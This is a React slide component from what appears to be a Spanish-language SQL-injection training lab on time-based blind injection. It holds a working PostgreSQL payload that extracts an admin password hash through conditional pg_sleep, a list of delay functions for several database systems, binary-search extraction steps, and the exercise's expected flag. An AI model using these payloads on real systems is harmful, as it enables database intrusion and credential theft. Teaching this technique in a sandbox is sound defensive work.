import { SlideShell, CodeBlock } from '@/components/SlideUI';
import { SqlConsole } from '@/components/SqlConsole';
import { Target, Lightbulb, Clock, ChevronRight } from 'lucide-react';
import type { QueryResult, SchemaInfo } from '@/hooks/useSqlEngine';

interface ExerciseSlideProps {
  number: number;
  total: number;
  executeFn: (sql: string) => Promise<QueryResult>;
  schema: SchemaInfo;
  ready: boolean;
}

export function SlideTimeBased({ number, total, executeFn, schema, ready }: ExerciseSlideProps) {
  return (
    <SlideShell
      section="Ataques Inferenciales"
      title="Blind SQLi — Time-Based"
      subtitle="Canal encubierto: inferir datos por el tiempo de respuesta"
      number={number}
      total={total}
      accent="amber"
    >
      <div className="grid lg:grid-cols-[1fr_1.1fr] gap-5">
        <div className="space-y-4">
          <div className="rounded-xl border border-slate-700/50 bg-slate-900/30 p-4">
            <h3 className="text-sm font-semibold text-white mb-2 flex items-center gap-2">
              <Clock className="w-4 h-4 text-amber-400" /> Canal de timing
            </h3>
            <p className="text-xs text-slate-400 leading-relaxed">
              Cuando la app <strong className="text-slate-200">no muestra ninguna diferencia</strong> entre
              verdadero y falso (siempre HTTP 200, misma página), el atacante usa el <strong className="text-slate-200">tiempo
              de respuesta</strong> como señal. Si la condición es verdadera, la query duerme N segundos.
            </p>
          </div>

          <CodeBlock
            title="Estructura del payload (PostgreSQL)"
            variant="danger"
            code={`SELECT * FROM products
WHERE category = 'Peripherals'
  AND (SELECT CASE WHEN
        ascii(substring(
          (SELECT password_hash FROM users
           WHERE username='admin'), 1, 1)) > 'm'
        THEN pg_sleep(5)
        ELSE pg_sleep(0)
      END);`}
            highlightLines={[4, 5, 6, 7, 8, 9, 10]}
          />

          <div className="rounded-xl border border-slate-700/50 bg-slate-900/30 p-4">
            <h4 className="text-xs font-semibold text-slate-300 mb-2">Funciones de retardo por DBMS</h4>
            <div className="space-y-1 text-xs font-mono">
              <div className="flex items-center gap-2"><span className="text-blue-400 w-24">PostgreSQL</span><code className="text-slate-400">pg_sleep(n)</code></div>
              <div className="flex items-center gap-2"><span className="text-green-400 w-24">MySQL</span><code className="text-slate-400">SLEEP(n), BENCHMARK(N,expr)</code></div>
              <div className="flex items-center gap-2"><span className="text-amber-400 w-24">SQL Server</span><code className="text-slate-400">WAITFOR DELAY '0:0:5'</code></div>
              <div className="flex items-center gap-2"><span className="text-cyan-400 w-24">Oracle</span><code className="text-slate-400">DBMS_LOCK.sleep(n)</code></div>
              <div className="flex items-center gap-2"><span className="text-slate-400 w-24">SQLite</span><code className="text-slate-400">randomblob(1e8) — CPU-bound</code></div>
            </div>
          </div>
        </div>

        <div className="space-y-3">
          <div className="rounded-xl border border-amber-800/40 bg-amber-950/10 p-4">
            <div className="flex items-start gap-3">
              <Target className="w-5 h-5 text-amber-400 flex-shrink-0 mt-0.5" />
              <div>
                <h4 className="text-sm font-semibold text-amber-400 mb-1">Ejercicio 4</h4>
                <p className="text-xs text-slate-400 leading-relaxed mb-1">
                  La app no muestra diferencias. Tu única señal es el tiempo de respuesta.
                </p>
                <p className="text-xs text-slate-400">
                  <strong className="text-amber-400">Objetivo:</strong> Usa <code className="font-mono text-amber-300">pg_sleep()</code> condicional y extrae <code className="font-mono text-amber-300">sqli_flag_3</code>.
                </p>
              </div>
            </div>
          </div>

          <div className="rounded-xl border border-blue-800/40 bg-blue-950/10 p-4">
            <div className="flex items-start gap-3">
              <Lightbulb className="w-4 h-4 text-blue-400 flex-shrink-0 mt-0.5" />
              <div>
                <h4 className="text-xs font-semibold text-blue-400 mb-1.5">Estrategia</h4>
                <div className="space-y-1">
                  {[
                    'SELECT pg_sleep(2) — observa el executionTime',
                    'CASE WHEN condición THEN pg_sleep(2) ELSE pg_sleep(0) END',
                    'Si executionTime > 2000ms → condición TRUE',
                    'Aplica búsqueda binaria con ascii(substring())',
                  ].map((step, i) => (
                    <div key={i} className="flex items-start gap-2 text-xs text-slate-400">
                      <ChevronRight className="w-3 h-3 text-blue-500 flex-shrink-0 mt-0.5" />
                      <code className="font-mono text-slate-300">{step}</code>
                    </div>
                  ))}
                </div>
              </div>
            </div>
          </div>

          {ready ? (
            <SqlConsole
              executeFn={executeFn}
              schema={schema}
              title="Time-Based Blind — Laboratorio"
              initialQuery={`-- Observa el executionTime (ms)
SELECT pg_sleep(2);

-- Condición: si el 1er carácter del flag > 'S', duerme 2s
SELECT * FROM products WHERE category = 'Peripherals'
  AND (SELECT CASE WHEN
        ascii(substring((SELECT flag_value FROM flag_secrets
          WHERE flag_key='sqli_flag_3'), 1, 1)) > 83
        THEN pg_sleep(2) ELSE pg_sleep(0) END) = 'pg_sleep';`}
              expectedFlag="SQLI{t1m3_b4s3d_bl1nd_1nj3ct10n}"
              hint="Si executionTime > 2000ms → TRUE"
              height="h-40"
            />
          ) : (
            <div className="glass rounded-xl p-8 text-center text-slate-500 text-sm">Cargando PostgreSQL...</div>
          )}

          <div className="grid grid-cols-3 gap-2">
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Tipo</div>
              <div className="text-xs font-mono text-amber-400 mt-0.5">Inferential</div>
            </div>
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Señal</div>
              <div className="text-xs font-mono text-blue-400 mt-0.5">Latencia (ms)</div>
            </div>
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Flag</div>
              <div className="text-xs font-mono text-green-400 mt-0.5">sqli_flag_3</div>
            </div>
          </div>
        </div>
      </div>
    </SlideShell>
  );
}
